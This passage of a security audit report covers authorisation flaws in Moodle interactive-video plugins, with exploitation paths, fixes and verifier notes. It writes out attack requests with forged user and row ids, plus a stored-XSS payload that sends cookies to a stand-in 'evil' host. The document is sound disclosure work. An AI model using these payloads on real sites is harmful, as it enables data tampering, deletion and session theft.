Get: a row in interactivevideo_items bound to instance 42 with type forced to 'playlist' and timestamp -1, and with title, content, iframeurl, xp, displayoptions, hascompletion, completiontracking, contentid, requiremintime, advanced, char1-3, intg1-3 and text1-3 all exactly as sent. Three concrete consequences:
(a) Grading denial of service across the whole activity. locallib.php:354-356 and lib.php:931-933 both count an item toward the completion denominator whenever hascompletion == 1 and timestamp < 0 — a negative timestamp is explicitly exempted from the trimmed-window filter. lib.php:1015-1019 then sets totalitems = count of those and totalxp = their xp sum. The playlist type declares hascompletion => false in classes/main.php:38 and its AMD module offers no completion action, so the injected item can never be completed by anyone. Every learner in that activity is permanently capped below 100% and their XP fraction is diluted by the 100000 the attacker chose.
(b) Panel hijack. amd/src/main.js:27 picks the row with `annotations.find(a => a.type === 'playlist')` and feeds its char1/char2/char3/intg1/intg2/intg3/text1 into the sidebar, so the attacker decides, for every learner who opens that video, whether the playlist auto-expands, whether the section selector is hidden, whether non-IV modules are listed, and which activities appear in the custom list.
(c) Cross-course config read. The response echoes the merged interactivevideo_defaults row for any courseid the attacker names, disclosing that course's default interaction settings.

Nothing enforces one playlist per instance either (main.php:41 declares allowmultiple => false but only the editor UI honours it), so the call can simply be repeated to pile rows onto the same activity.

**Suggested fix:** Derive authority from the object. Resolve the course module from the row being created — interactivevideo_util::resolve_instance_context($data['annotationid']) — then validate_context() that context, require_login with the cm, and require_capability('mod/interactivevideo:edit', $context). Force courseid/cmid/contextid from the resolved cm ($cm->course, $cm->id or $cm->instance per the column's real meaning, $context->id) instead of trusting the payload, and reject the call if the resolved instance is not an interactivevideo. Also drop the caller's `id`, `hascompletion` and `xp` if the type declares hascompletion => false, change db/services.php to 'type' => 'write', and add a `capabilities` entry.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Unchanged in substance. Three detail corrections: (1) the AMD citation should be ivplaylist/amd/build/main.min.js:1, not amd/src/main.js:27 — this checkout ships no amd/src, though the cited logic (`this.annotations.find(annotation => "playlist" === annotation.type)` feeding char1/char2/char3/intg1-3/text1) is present verbatim in the built file. (2) The injected row is not visible to the player immediately: add.php never invalidates the `iv_items_by_cmid` MUC cache that both locallib.php:97-101 and lib.php:901-908 read through, so consequence (b) and the lib.php half of (a) wait for the next cache invalidation; the authoritative grading path at locallib.php:350 queries $DB directly and IS immediate. (3) lib.php:911-913 additionally filters items by `strpos($contenttypes, $item->type)`, so the course-page denominator also requires 'playlist' to be present in the enablecontenttypes admin setting; locallib.php::get_completion_items applies no such filter, so the grading denominator is poisoned regardless.

**Severity:** none — critical confirmed

SURVIVES. Read every guard in the chain; none of them gates.

CONFIRMED, file:line:
- ivplaylist/classes/external/add.php:52-84. execute() does validate_parameters() (:55), require_login() (:59), json_decode of caller blob (:61), then $DB->insert_record('interactivevideo_items', (object)$data) at :79. There is no validate_context(), no require_capability(), and no context derivation anywhere in the file. annotationid, cmid, courseid and contextid all originate in the caller's JSON and are never checked.
- ivplaylist/db/services.php:31-37. 'ajax' => true, 'services' => [MOODLE_OFFICIAL_MOBILE_SERVICE], and NO 'capabilities' key. Also 'type' => 'read' while the function writes — cosmetic, not a gate.
- ivplaylist/classes/main.php:38 declares 'hascompletion' => false and :41 'allowmultiple' => false (editor-UI only), as claimed.

REFUTATION ATTEMPTS, ALL FAILED:
1. Core does NOT enforce the services.php 'capabilities' key. moodle 5.2 core: lib/external/classes/external_api.php:181-253 — call_external_function's only gates are allowed_from_ajax (:211, satisfied by 'ajax' => true), isloggedin() and require_sesskey() (:216-224). 'capabilities' is never consulted; external_function_info (:107-158) stores only ajax/loginrequired/readonlysession.
2. moodle 5.2 core: lib/ajax/service.php adds nothing — it sets external_settings and calls external_api::call_external_function($methodname, $args, true).
3. PARAM_TEXT does not break the payload. public/lib/classes/param.php:848 clean_param_value_text() is fix_utf8() + strip_tags() with multilang special-casing; braces, quotes, digits, backslashes and & pass through untouched. The finding's characterisation is accurate.
4. Extra/unknown keys do not make the insert throw. pgsql_native_moodle_database::insert_record (public/lib/dml/pgsql_native_moodle_database.php:1184-1195) skips 'id' and every key absent from get_columns(). Confirms 'formattedtitle' and a defaults-row 'id' are harmless.
5. The stored contextid does not constrain reads — which strengthens, not weakens, the finding. locallib.php:99 and lib.php:902-908 both select on annotationid = $cm->instance alone; the contextid column is never a filter. The attacker needs no plausible contextid.
6. Completion-denominator claim verified. mod locallib.php:355-356 — `$item->timestamp < 0` is an explicit exemption from the trimmed-window filter, ANDed with `hascompletion == 1`. mod lib.php:933 is the same predicate; lib.php:1015-1019 sets totalitems = count($relevantitems) and totalxp = array_sum(array_column($relevantitems,'xp')) and divides completeditems by totalitems. An item that can never be completed permanently caps every learner below 100%.
7. Schema verified in mod db/install.xml: interactivevideo_items carries annotationid, cmid, courseid, contextid, title, iframeurl, content, xp, displayoptions, type, contentid, hascompletion, completiontracking, advanced, intg1-3, char1-3, text1-3, requiremintime — every column the finding names.
8. No local_ivplaylist_add_is_allowed_from_ajax and no override_webservice_execution callback exists in the plugin (grepped); lib.php only declares local_ivplaylist_ivplugin().

ADDITIONAL CAVEAT WORTH RECORDING (does not refute): interactivevideo_defaults has no cmid/annotationid/contextid/title/iframeurl/contentid columns, so the merge at add.php:69-73 can never overwrite the ids that decide WHICH object is written. It can overwrite xp/hascompletion/char*/intg*/text*/content/advanced/displayoptions/completiontracking/requiremintime when a defaults row happens to exist for the named (courseid, 'playlist') — the attacker sidesteps that by naming a courseid with no such row, retaining full control of every field.

The cross-course config read at :81-83 is also confirmed: json_encode($data) echoes the merged defaults row for any courseid the caller names.

Blast radius as stated: any authenticated account (student, self-registered, mobile token holder), no enrolment in the target course, one AJAX POST with its own sesskey, writes an arbitrary row bound to any interactivevideo instance site-wide. Matches the 'critical' bar (any-authenticated-user write across courses).

</details>

---

### [local_ivpoll] submit_poll writes the vote using the caller's raw cmid/annotationid; the poll item is never tied to the validated course module

**Where:** `ivpoll/classes/external/submit_poll.php:79-125 (item fetch :98; writes :111-113, :119, :124)`  
**Verification verdict:** CONFIRMED (high confidence)

The course module is derived from `contextid` (:79-85) and used only for require_login (:88), require_capability (:91) and to build the table names (:97, :100). The poll item is then loaded by `annotationid` alone — `$DB->get_record($itemtable, ['id' => $params['annotationid'], 'type' => 'poll'], '*', MUST_EXIST)` (:98) — with no comparison of `$item->annotationid` to `$cm->instance` or `$item->cmid` to `$cm->id`. The row written back carries `$record->cmid = $params['cmid']` (:111), `$record->annotationid = $params['annotationid']` (:112) and `$record->completionid = $params['completionid']` (:113), all straight from the request. Nothing in helper::validate_poll_submission() (helper.php:158-215) checks module membership either — it validates only the item type, the option values, and (on update) the log row's owner. The authorising object and the written object are therefore completely disjoint.

**How it fails:** Caller: any authenticated user holding mod/interactivevideo:view on a single interactive video anywhere on the site (the student archetype; guest is also CAP_ALLOW per the mod's db/access.php:81, so on a guest-accessible course an unauthenticated visitor qualifies by sending userid=1). Say the attacker is a student in course A, activity A has module context 500 and instance 40. Target: a poll item id 9 living in activity B (instance 55) in course B, where the attacker has no enrolment. The attacker reads B's option values first (see the get_results aggregate finding, or by brute force — invalid values return 'invalidpolloptions' while valid ones return the stored record). They then POST to local_ivpoll_submit_poll with contextid=500, cmid=55, annotationid=9, userid=<own id>, id=0, completionid=0, options=["<a valid value of item 9>"]. Server side: context 500 is a context_module so $cm resolves to activity A, require_login passes for course A, mod/interactivevideo:view passes on context 500, userid == $USER->id passes, item 9 loads because only its id and type are checked, validate_poll_submission passes because the option belongs to item 9. The insert at :124 lands a row in interactivevideo_log with cmid=55, annotationid=9, char1='poll', userid=<attacker>. Result: a vote cast in a course the attacker is not enrolled in, counted by get_results and by helper::build_result_summary for every legitimate participant of poll 9, and a per-user log row created for the attacker inside activity B that the mod's report and privacy exports will surface. Repeating the call with different option values, or with the loop from the next finding, lets one outsider decide the outcome of any poll on the site.

**Suggested fix:** Resolve the module from the object: load the item first, then derive [$cm, $context] from `$item->annotationid` via interactivevideo_util::resolve_instance_context() (or resolve_item_context($item->id)), require_login and require_capability against THAT context, and ignore the supplied contextid/cmid entirely. Write `$record->cmid = $cm->instance` and `$record->annotationid = $item->id`. Derive completionid server-side from the caller's own interactivevideo_completion row for ($cm->instance, $USER->id) instead of accepting it — or drop the parameter and let the mod's save_progress stamp it.

<details><summary>Independent verification</summary>

**Correction from the verifier:** submit_poll (ivpoll/classes/external/submit_poll.php) authorises against the caller-supplied contextid but never binds the poll item to that course module: the item is loaded by id alone at :98 (`$DB->get_record($itemtable, ['id' => $params['annotationid'], 'type' => 'poll'], '*', MUST_EXIST)`) with no `$item->annotationid == $cm->instance` (or `$item->cmid == $cm->instance`) check, and the row written back carries the raw request values `cmid` (:111), `annotationid` (:112) and `completionid` (:113). Any user holding mod/interactivevideo:view on ONE interactive video anywhere on the site can therefore insert a vote log row into an interactive video in a course they are not enrolled in. The claim is confirmed as written except for the parenthetical about unauthenticated guests: core requires a login and a valid sesskey for this call (external_api::call_external_function, moodle-501 public/lib/external/classes/external_api.php:216-225), so the weakest attacker is a *guest-session* visitor on a guest-enabled course holding the guest archetype's mod/interactivevideo:view — not an unauthenticated one.

**Severity:** none — critical stands (any authenticated user with only mod/interactivevideo:view somewhere gets a cross-course write)

Read submit_poll.php in full, helper.php (validate_poll_submission :158-215), get_results.php, db/services.php, mod db/install.xml and core's external_api::call_external_function.

Guards that actually run, and why none of them closes the gap:
- :79-85 `\context::instance_by_id($contextid)`; when it is a context_module the cm is derived from the CONTEXT (so cm and context are consistent with each other — but consistent with activity A, never with the item).
- :88 `require_login($course, false, $cm)` and :91 `require_capability('mod/'.$modname.':view', $context)` — both scoped to A.
- :93-95 `$params['userid'] != $USER->id` throws, so no cross-USER write; the gap is cross-COURSE/cross-ACTIVITY.
- helper::validate_poll_submission checks item type (:167), that the selected values are in the item's own option list (:190-197), single/multi (:185-188), the due date (:199-214) and, on the update path only, that the existing log row is the caller's own and already points at this item (:204-211). Nothing anywhere compares the item to $cm. Confirmed: no occurrence of `$cm->instance` or `$cm->id` after :90 in the file.
- db/services.php:38-44 declares it 'write', ajax=>true, no capability/loginrequired override, so lib/ajax/service.php reaches it with only a session + sesskey.

The insert at :124 cannot fail on schema grounds: every interactivevideo_log column other than id is nullable or defaulted (db/install.xml:99-124).

Two things that strengthen rather than weaken the finding:
1. The prerequisite "attacker must know a valid option value of the target poll" is satisfied by this same plugin. get_results.php:137-148 loads the item by annotationid alone (:143) and, when `includeaggregates=1` with `userid=<own id>`, re-fetches ALL users' rows (:140) and returns a summary JSON keyed by the target item's option values — while the only capability check that ran was mod/interactivevideo:view on the attacker's own context (:108, and the userid==$USER->id branch at :110 is not entered). So one read call yields the vocabulary the write call needs.
2. The injected row is counted for legitimate viewers: get_results::fetch_poll_log_records filters on `l.cmid = :cmid AND l.annotationid = :annotationid` (:183-191, :249-253) — exactly the pair the attacker forged — so activity B's own participants and its report see the outside vote via helper::build_result_summary.

Secondary, same root cause, worth folding into the fix: on the update branch the caller can also rewrite the `cmid` of their own legitimate log row to any value (:111 + :119), since validate_poll_submission only re-checks userid/annotationid/char1 (:204-211) — a self-service way to move one's own vote between activities and corrupt the per-activity tallies.

Correct fix shape: after loading the item, require `(int)$item->annotationid === (int)$cm->instance` (per the fleet's domain fact that items.annotationid holds the instance id), and set `$record->cmid = $cm->instance` / `$record->annotationid = $item->id` from the derived objects rather than from $params; the completionid likewise needs to be resolved against the caller's own completion row for that instance instead of accepted verbatim.

</details>

---

### [local_ivreaction] update_field writes any caller-named column of any interactivevideo_log row site-wide; chains to steal other learners' uploaded files

**Where:** `classes/external/post.php:1173-1218 (guard 1192, write 1196)`  
**Verification verdict:** CONFIRMED (high confidence)

update_field loads the row by a caller-supplied id with MUST_EXIST and no ownership, activity or context predicate, validates the caller-supplied column name only with property_exists() against the fetched record, and then set_field()s the caller-supplied value into it. Every one of the 23 columns of interactivevideo_log is writable on every row on the site — including userid, cmid, annotationid, completionid, intg1..6 and text1..3. The column name is not an SQL injection (property_exists confines it to real columns) but it is an unrestricted column write. The only gate is default_validation()'s mod/interactivevideo:view on a context the caller also chose.

**How it fails:** A student enrolled in any one course calls local_ivreaction_update_field with contextid = the module context they legitimately hold :view on, and jsondata {"id": <victim log row id>, "field": "userid", "value": <attacker userid>, "returncomment": false}. Log row ids are sequential integers, so the victim rows are enumerable. The row is now owned by the attacker. mod_interactivevideo's file server (lib.php:527-535) resolves attachments/text1/text2/text3 by log id and serves them without mod/interactivevideo:viewreport only when log.userid == $USER->id — so the attacker now downloads that learner's submitted answer files from any activity in any course. Variants: field="intg4" marks any Q&A resolved; field="text2" plants a moderation flag on any comment; field="annotationid"/"cmid" relocates another user's submission into an activity the attacker controls; field="text1" rewrites any stored answer.

**Suggested fix:** Replace the property_exists() check with a hard allowlist of the columns this plugin legitimately edits (text2, intg4). Load the row, resolve its course module from interactivevideo_log.cmid (which is the INSTANCE id) via get_coursemodule_from_instance, and require mod/interactivevideo:view plus (row->userid === $USER->id || mod/interactivevideo:edit) against THAT module's context, ignoring the supplied contextid.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivreaction/classes/external/post.php:1173-1218 — update_field is an unrestricted read/write primitive over every row of interactivevideo_log site-wide. The only gate is default_validation() (:968-984): context::instance_by_id() on a CALLER-SUPPLIED contextid, validate_context(), guest rejection, and require_capability('mod/interactivevideo:view', $context) — a capability every student archetype holds at CONTEXT_MODULE (mod/interactivevideo db/access.php:77-87). Registered in db/services.php:103-109 with ajax=>true, type=>write, no capabilities key. The row is then loaded at :1182-1184 with $DB->get_record('interactivevideo_log', ['id' => $jsondata['id']], '*', MUST_EXIST) — no userid, cmid, annotationid or context predicate tying it to the authorising context — the caller-named column is validated only by property_exists() against that '*' record (:1192), and $DB->set_field() writes the caller's value into it (:1196). All 23 columns of the table are writable on every row (id, userid, cmid, annotationid, completionid, attachments, intg1-6, char1-6, text1-3, timecreated, timemodified), including the primary key. Not SQL injection — property_exists confines $field to real column names. EXPLOITATION (write): a student enrolled in any one course POSTs local_ivreaction_update_field with contextid = their own IV module context and jsondata {"id": <any log row id>, "field": "text1", "value": "..."}; log ids are sequential so rows are enumerable, and the row may belong to any user in any course. EXPLOITATION (read — stronger than originally claimed): with "returncomment": true (:1199-1205) the call routes to get_comment(), whose SQL at :880-892 selects il.* joined to {user} on il.id = :id with no ownership or activity predicate, so a no-op write (e.g. field "timemodified" set to its current value) returns the victim row in full — text1/text2/text3, every char*/intg*, plus the owner's fullname and user picture. That is a site-wide read of any learner's stored answer in any course. CORRECTION to the original finding's impact: the claimed cross-course file theft is overstated. Flipping userid does defeat the per-user check at mod/interactivevideo lib.php:532-534, but lib.php:517-519 calls require_login($course, true, $cm) for the log areas BEFORE it, and get_file() at :544 keys on the URL's module context — so uploads can only be harvested from activities the attacker can already reach, and rewriting cmid/annotationid does not relocate the files (they remain in the source module's context). The finding's semantic variants (intg4 = Q&A resolved, text2 = moderation flag) were not verified against ivreaction's own field usage; the generic arbitrary-column write is what holds.

**Severity:** none — critical confirmed (any-authenticated-user cross-course read AND write)

Verified by reading: post.php default_validation (:968-984), update_field (:1173-1218), get_comment (:868-923); local_ivreaction/db/services.php:103-109 (ajax=>true, no capabilities key, $services empty so AJAX-session only, guest rejected at :979-981); mod/interactivevideo db/access.php:77-87 (view = CONTEXT_MODULE, student CAP_ALLOW); mod/interactivevideo db/install.xml interactivevideo_log (counted 23 columns, matching the claim); mod/interactivevideo lib.php:498-551 (file serving). The endpoint is live, not dead code: the plugin ships only amd/build, and reactionService.min.js.map contains a static updateField(contextid, jsondata) wrapper that forwards arbitrary jsondata. Two attempted refutations both failed: (1) validate_context does force require_login on the chosen course/cm, but that only constrains the CONTEXT the caller picks, never the row id acted on — the exact defect class in the fleet rule; (2) property_exists blocks SQL injection but not column choice, since the record is fetched with '*'. get_comment (:868) carries the same missing predicate independently and is worth filing as its own finding.

</details>

---

### [local_ivreaction] delete_comment destroys any comment, reply, question or note on the site, keyed on a guessable client-generated id

**Where:** `classes/external/post.php:769-795 (deletes at 785 and 787)`  
**Verification verdict:** CONFIRMED (high confidence)

delete_comment deletes on ['intg1' => $commentid, 'char2' => $type, 'char1' => 'reaction'] and ['intg2' => $commentid, ...] with NO cmid, annotationid, userid or context predicate. Nothing ties $commentid to the validated context, and nothing checks ownership. intg1 is not a database id: main.js:518 and 627 set it to `new Date().getTime()`, a millisecond wall-clock timestamp supplied by the client, so it is both guessable and collidable. The delete is therefore site-wide by construction — a single call removes every matching row in every course.

**How it fails:** Any authenticated user with mod/interactivevideo:view in one course calls local_ivreaction_delete_comment with their own module contextid and jsondata {"intg1": <target>, "char2": "comment"}. Two options: (a) read a target's intg1 straight out of the DOM (templates/comment/comment.mustache:24 renders it as data-uid on every visible comment) and delete that thread plus all its replies; (b) sweep intg1 across a millisecond range covering the course's activity period to mass-delete every comment, reply, Q&A and private note in every interactive video on the site, since a wall-clock timestamp is not namespaced per activity. char2="note" destroys learners' private notes, which nobody but the author can even read.

**Suggested fix:** Load the parent row by its real primary key, derive the course module from its cmid (instance id), require ownership or mod/interactivevideo:edit on that module's context, and scope both delete_records calls with cmid and annotationid taken from the loaded row rather than from the payload.

<details><summary>Independent verification</summary>

**Correction from the verifier:** delete_comment (classes/external/post.php:769) deletes interactivevideo_log rows on ['intg2' => $commentid, 'char2' => $type, 'char1' => 'reaction'] (:785) and ['intg1' => $commentid, ...] (:787) with no cmid, annotationid, userid, courseid or context predicate and no ownership check. Its only guard, default_validation() (:968-985), validates a caller-supplied contextid and requires mod/interactivevideo:view in THAT context, never relating it to the row deleted. $commentid/$type come from the decoded JSON (:780-781) with only a non-empty test (:776). intg1 is a client-generated millisecond timestamp (amd/src/main.js:518, :627, recovered from amd/build/main.min.js.map), not a database id, and is rendered as data-uid in templates/comment/comment.mustache:24, templates/comment/reply.mustache:23 and templates/note/note.mustache:29. EXPLOITATION (confirmed): any authenticated user holding mod/interactivevideo:view in one activity calls local_ivreaction_delete_comment with their own contextid and jsondata {"intg1": <target>, "char2": "comment"|"note"|"qa"}, reading the target's intg1 out of the DOM, and destroys that thread plus every reply (the intg2 predicate) — including other learners' private notes (char2="note"), which only their author can read. Because no predicate binds the delete to a course or activity, any intg1 the attacker learns from any other course is equally deletable. CORRECTION to the original write-up: the "sweep intg1 across a millisecond range" mass-deletion path is overstated — a day of wall-clock is 86.4M values, one web-service call each, so untargeted site-wide destruction is impractical; the cross-course reach is architecturally real but requires first obtaining intg1 values from content the attacker can see.

**Severity:** critical is defensible and I would keep it — unbounded, unauthenticated-by-object destruction of other users' data including private notes, reachable by any enrolled user with only :view, with no ownership predicate at all. Strictly by the stated rubric it sits on the critical/high boundary, since the caller needs mod/interactivevideo:view somewhere rather than being any authenticated user, and the practical blast radius is bounded by which intg1 values the attacker can observe rather than by the query. If the fleet wants the rubric applied literally, high; the destructive and irrecoverable nature argues for critical.

Refutation attempts, all failed: (1) db/services.php declares local_ivreaction_delete_comment with ajax => true, type => write, no capabilities key and no extra gating — the definition adds nothing. (2) delete_comment_parameters (:80) just returns default_parameters(), so jsondata is PARAM_RAW with no schema. (3) Nothing between :771 and :785 loads the row, resolves a course module, or compares anything — I read the whole function body. (4) No lib.php callback, no db/access.php (the plugin ships none), no observer intercepts it. (5) The sibling edit_comment DOES check ownership at :1085 and :1093 ($comment->userid != $USER->id plus mod/interactivevideo:edit), which proves the omission in delete_comment is a real gap and not a convention handled elsewhere. Verified line numbers exactly: function at 769, deletes at 785 and 787, mustache data-uid at comment.mustache:24. Note the plugin ships no amd/src — main.js line numbers were recovered from sourcesContent in amd/build/main.min.js.map and match the cited 518/627. char2 vocabulary is comment/note/qa/reaction; the finding's "question" corresponds to the stored value "qa", which the caller must send literally.

</details>

---

### [local_ivreaction] edit_comment rewrites the body of any interactivevideo_log row on the site, which is also the injection point for the stored XSS

**Where:** `classes/external/post.php:819-846 (load 825-827, write 837)`  
**Verification verdict:** CONFIRMED (high confidence)

edit_comment loads the row by a caller-supplied id with MUST_EXIST, no ownership check, no cmid/annotationid predicate and no relation to the validated context, then overwrites text1 (the rendered body) and char3, and update_record()s it. It also json_decodes the raw $jsondata argument rather than the validated $params['jsondata'] (line 824). The stored value is never passed through format_text(), clean_text() or any sanitiser, and templates/comment/body.mustache:22 renders it with a triple-stash.

**How it fails:** A student with mod/interactivevideo:view in one course calls local_ivreaction_edit_comment with their own contextid and jsondata {"id": <any log row id>, "text1": {"body": "<img src=x onerror=fetch('//evil/'+document.cookie)>", "time":0, "addTime":false}}. The victim's comment in an unrelated course now carries the attacker's script, attributed to the victim, and fires in the browser of every learner and teacher who opens that activity's panel. The same call silently falsifies any learner's Q&A answer or private note anywhere on the site.

**Suggested fix:** Derive the module from the loaded row's cmid, require ownership or mod/interactivevideo:edit against that context, and sanitise the body server-side (clean_text with FORMAT_HTML, or format_text at render) instead of storing raw HTML for a triple-stash.

<details><summary>Independent verification</summary>

**Correction from the verifier:** edit_comment (ivreaction/classes/external/post.php:819-846) loads an interactivevideo_log row by a caller-supplied id (:825-827, MUST_EXIST, no cmid/annotationid/userid/char1 predicate, no relation to the validated context) and update_record()s text1 (:833), char3 (:835) and timemodified. The only guard is default_validation (:968-985), which resolves the caller-supplied contextid and checks mod/interactivevideo:view against it — a capability CAP_ALLOW for the student archetype (mod_interactivevideo/db/access.php:77-87). db/services.php registers the function ajax=>true, type=>write, with no capabilities key, so /lib/ajax/service.php reaches it for any logged-in non-guest. The stored value passes through no format_text/clean_text/clean_param (none exist under classes/) and is rendered with a triple-stash at templates/comment/body.mustache:22 via renderComment (amd/build/main.min.js.map -> main.js:1718-1724), which only applies encodeMention/encodeTimestamp. Client-side canedit/owner flags (main.js:1748-1760) are cosmetic; the edit request (main.js:1440-1450, 1495-1505) carries only contextid, id, text1 and char3. Two refinements to the original wording: (a) the $jsondata-vs-$params['jsondata'] slip at :824 is real but immaterial, since jsondata is PARAM_RAW and validate_parameters does nothing to it; (b) the XSS sink is also reachable through create() (:294-302), which is equally unsanitised — what edit_comment uniquely adds is the cross-user/cross-course write and the false attribution. The write is not restricted to char1='reaction' rows, so any log row (including per-user content-type state such as H5P resume or PDF page) can be overwritten, and get_comment (:866+) has the identical missing predicate, giving trivial site-wide read/enumeration to locate targets.

**Severity:** none — critical stands (any authenticated user with student-level :view in one course obtains an arbitrary cross-course write to interactivevideo_log site-wide, plus stored XSS attributed to the victim)

Read the full function, default_validation, db/services.php, the mod's db/access.php archetypes, the Mustache template, and the compiled JS caller and renderer (the plugin ships amd/build only; source recovered from main.min.js.map). Every guard that runs before line 837 was checked: parameter validation is PARAM_INT/PARAM_RAW only; validate_context validates the context the attacker chose; the capability check is against that same attacker-chosen context; there is no sesskey/ownership/enrolment relation between the context and the row. Exploitation as described: a student POSTs to /lib/ajax/service.php with methodname local_ivreaction_edit_comment, args {contextid: <their own module context>, jsondata: "{\"id\":<any log row id>,\"text1\":{\"body\":\"<img src=x onerror=...>\",\"time\":0,\"addTime\":false}}"} and the target row's body is replaced, still attributed to its original userid, and rendered unescaped to every viewer of that activity's reaction panel in the other course. The if (!$comment) at :828 is dead code under MUST_EXIST, which is harmless. Nothing in the plugin, the mod, or the Moodle WS layer refutes any part of the mechanism.

</details>

---

### [local_ivreaction] create inserts a fully caller-controlled row into interactivevideo_log — arbitrary author, arbitrary activity, arbitrary course

**Where:** `classes/external/post.php:290-307 (userid 296, insert 302)`  
**Verification verdict:** CONFIRMED (high confidence)

create() takes the decoded JSON payload and passes the whole array to insert_record('interactivevideo_log', $jsondata) after setting only timecreated/timemodified and json_encoding text1. Line 296 reads `$jsondata['userid'] = $jsondata['userid'] ?? $USER->id;` — the caller's userid wins whenever it is supplied, and main.js:512/620/2227 always supplies it. cmid (the instance id), annotationid, completionid, char1/2/3, intg1..4 and text1..3 are all taken verbatim. Nothing checks that cmid/annotationid belong to the course whose context was validated.

**How it fails:** A student with mod/interactivevideo:view in one course posts local_ivreaction_create with their own contextid and jsondata {"userid": <victim userid>, "cmid": <instance id of an activity in another course>, "annotationid": <that activity's reaction item>, "char1": "reaction", "char2": "comment", "intg1": 1755000000000, "intg2": 0, "text1": {"body":"..."}}. The result is a comment in a course the attacker is not enrolled in, displayed under the victim's name and avatar (get_comments joins {user} on il.userid, so the forged authorship renders as genuine). With char2="note" the forged row lands in a victim's private notes; with char2="qa" it becomes a question attributed to them.

**Suggested fix:** Force userid = $USER->id. Resolve the module from annotationid via interactivevideo_items and require that its context matches the validated one; build the insert from an explicit column allowlist rather than from the decoded payload.

<details><summary>Independent verification</summary>

**Severity:** none — critical confirmed

Claim verified line by line; every guard on the path was read and none constrains the write.

SERVICE REACHABILITY: db/services.php declares local_ivreaction_create with classname local_ivreaction\external\post, methodname create, type=write, ajax=true. No 'capabilities' key and no login restriction beyond the method's own checks — callable by any logged-in user through service-ajax.php (sesskey is CSRF, not authz).

THE ONLY GUARD (classes/external/post.php:968-985, default_validation): context::instance_by_id($params['contextid']) at :975 on the CALLER-SUPPLIED contextid, validate_context() at :977, require_capability('mod/interactivevideo:view', $context) at :983. mod/interactivevideo/db/access.php:77-87 grants that capability to the student archetype, so any enrolled learner passes it in their own course.

THE WRITE (classes/external/post.php:290-302): :290 create() declaration, :294 default_validation, :295 json_decode to array, :296 `$jsondata['userid'] = $jsondata['userid'] ?? $USER->id;`, :302 `$DB->insert_record('interactivevideo_log', $jsondata)`. $context is never referenced again inside create(). Nothing relates cmid/annotationid/completionid to the validated context.

REFUTATION ATTEMPTS, ALL FAILED:
1. "insert_record aborts on the extra JSON keys" — no. pgsql_native_moodle_database::insert_record (verified at moodle 5.1 core: lib/dml/pgsql_native_moodle_database.php:1186-1195) drops 'id' and any field absent from get_columns() with a silent continue. Keys like replyto/htmlmessage/textmessage/courseid vanish; userid, cmid, annotationid, completionid, char1-6, intg1-6, text1-3 are all real columns (mod db/install.xml:99-124) and are stored verbatim.
2. "$USER overwrites userid later" — no. $USER is used only for response cosmetics: fullname($USER) at :310 and new user_picture($USER) at :313, applied to the returned payload after the row is already written.
3. "the capability is uncommon" — no, student archetype holds it.
4. "the forged row is invisible" — no. get_comments at :623-625 does `JOIN {user} u ON u.id = il.userid` and :729 sets `$comment->fullname = fullname($comment)`, so the forged authorship renders as genuine with the victim's name and avatar. For char2='note', :531-532 appends `AND il.userid = :userid` bound to the READER, so a forged note appears specifically in the victim's private notes; qa defaults to filters['author']='mine' (:446-455) with the same effect (:547-549).
5. Line numbers checked exactly: 290/296/302 as cited. The main.js cites are also exact — the repo ships no amd/src, but amd/build/main.min.js.map sourcesContent carries `userid: self.userid` at lines 512, 620 and 2227.

EXPLOITATION PATH CONFIRMED: an enrolled student calls local_ivreaction_create with contextid = a module context where they legitimately hold mod/interactivevideo:view, and jsondata {"userid": victimid, "cmid": instanceid-of-an-activity-in-another-course, "annotationid": that item's id, "completionid": arbitrary, "char1":"reaction", "char2":"comment"|"note"|"qa", "intg1": <ms ts>, "intg2": 0, "text1": {"body":"..."}}. Result: a row in a course they are not enrolled in, attributed to another user.

TWO POINTS THE CLAIM UNDERSTATES (no correction needed, worth recording):
- completionid is equally caller-controlled at :302, so the forged row can be bound to another user's interactivevideo_completion record.
- nothing checks that annotationid is a reaction-type item. Since interactivevideo_log doubles as per-user storage for other content types (H5P resume state, PDF page, analytics), the same call forges or pollutes another user's stored state for any content type on any activity site-wide.

Minor imprecision, not a defect in the claim: interactivevideo_log has no courseid column, so "arbitrary course" is reached via the unbound cmid (instance id) rather than a course field.

</details>

---

### [local_ivreaction] update_completion writes completiondetails on any interactivevideo_completion row, unlocked, and plants the payload for XSS in the teacher's report

**Where:** `classes/external/post.php:994-1035 (read 1008, reportView 1025, write 1028)`  
**Verification verdict:** CONFIRMED (high confidence)

update_completion takes completionid straight from the JSON, get_field()s that row's completiondetails, rebuilds the JSON array in PHP and set_field()s it back — with no ownership check, no check that the row belongs to the validated activity, and without interactivevideo_util::get_completion_lock(), which mod locallib.php:618 takes for exactly this column. reportView is set from $jsondata['reaction'] (post.php:1025) with no validation against the activity's configured emoji list or any character restriction.

**How it fails:** Completion row ids are sequential. A student with :view in one course calls local_ivreaction_update_completion with their own contextid and jsondata {"completionid": <any completion row>, "annotationid": <that activity's item id>, "reaction": "like", "hasDetails": false} and rewrites another learner's completion evidence in another course. Because the read-modify-write is unlocked, it also races mod_interactivevideo's own save_progress (locallib.php:618-663), which holds the lock and rewrites the same column — either writer's whole JSON blob is lost. Chained with the next finding, reaction carries a script payload instead of an emoji name.

**Suggested fix:** Resolve the completion row, require row->userid === $USER->id (or mod/interactivevideo:edit on the module derived from row->cmid), take get_completion_lock($cmid, $userid) around the read-modify-write, and validate reaction against the annotation's configured emoji list.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivreaction/classes/external/post.php:994-1035 (update_completion, registered in db/services.php as local_ivreaction_update_completion, type=write, ajax=true, no capabilities entry) performs an unauthorised, unlocked read-modify-write of interactivevideo_completion.completiondetails on an arbitrary row id.

The only guard is default_validation (post.php:968-984): validate_parameters, context::instance_by_id on the CALLER-SUPPLIED contextid, validate_context, isloggedin/isguestuser, then require_capability('mod/interactivevideo:view', $context) — a student-archetype capability. Authority therefore comes from the caller's own context, while the object written is identified by a second caller-supplied id that is never reconciled against it.

$completionid comes straight from the decoded JSON (:1003); the row is read by that id alone (:1008-1010); the JSON array is rebuilt in PHP (:1012-1027); and written back by that id alone (:1028-1030). No ownership check (userid is never read), no check that the row's cmid matches the validated activity, and no interactivevideo_util::get_completion_lock() — the lock mod_interactivevideo takes around this exact column in save_progress (locallib.php:618, inside a delegated transaction). reportView is taken unvalidated from $jsondata['reaction'] (:1025), with no check against the activity's configured emoji list and no character restriction.

